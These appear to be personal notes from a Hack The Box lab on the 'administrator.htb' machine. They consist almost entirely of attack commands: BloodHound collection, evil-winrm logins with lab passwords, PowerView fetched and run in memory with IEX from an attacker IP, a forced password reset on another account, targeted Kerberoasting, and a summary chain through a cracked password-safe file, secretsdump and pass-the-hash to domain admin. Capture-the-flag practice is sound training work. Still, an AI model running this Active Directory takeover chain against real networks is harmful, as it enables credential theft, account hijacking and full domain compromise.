
sudo apt install docker.io && sudo apt install docker-compose
sudo usermod -aG docker $USER
curl -L https://ghst.ly/getbhce > docker-compose.yml
sudo docker-compose pull && docker-compose up

bloodhound-python -d administrator.htb -c all -u olivia -p ichliebedich -ns 10.10.11.42 --zip

_evil-winrm_ _-i_ _10__.10.11.42_ _-u_ _olivia_ _-p_ _'ichliebedich'_

## force password change

IEX (New-Object Net.WebClient).DownloadString('http://10.10.14.222:80/PowerView.ps1')

Info: Establishing connection to remote endpoint
*Evil-WinRM* PS C:\Users\michael\Documents> IEX (New-Object
Net.WebClient).DownloadString('http://10.10.14.4:4000/PowerView.ps1')
*Evil-WinRM* PS C:\Users\michael\Documents> $SecPassword = ConvertTo-SecureString
'nirza123' -AsPlainText -Force
*Evil-WinRM* PS C:\Users\michael\Documents> $Cred = New-Object System.Management.Automation.PSCredential ('ADMINISTRATOR\michael', $SecPassword)
*Evil-WinRM* PS C:\Users\michael\Documents> $UserPassword = ConvertTo-
SecureString 'Password123!' -AsPlainText -Force
*Evil-WinRM* PS C:\Users\michael\Documents> Set-DomainUserPassword -Identity
benjamin -AccountPassword $UserPassword -Credential $Cred
*Evil-WinRM* PS C:\Users\michael\Documents>


## dcsync
sudo systemctl stop systemd-timesyncd chrony ntp 2>/dev/null || true
sudo ntpdate -u 10.129.26.171
sudo hwclock --systohc
date; date -u; sudo ntpdate -q 10.129.26.171
python3 targetedKerberoast.py --dc-ip 10.129.26.171 -d administrator.htb -u emily -p UXLCI5iETUsIBoFVTj8yQFKoHjXmb -U ethan



Foothold → Recon → Creds → Kerberoast → DCSync → PTH → ROOT — `ls; identify Backup.psafe3 → extract (tekieromucho) → get Emily creds → kerberoast Ethan → crack (limpbizkit) → secretsdump → evil-winrm -H <AdminHash> → root.txt`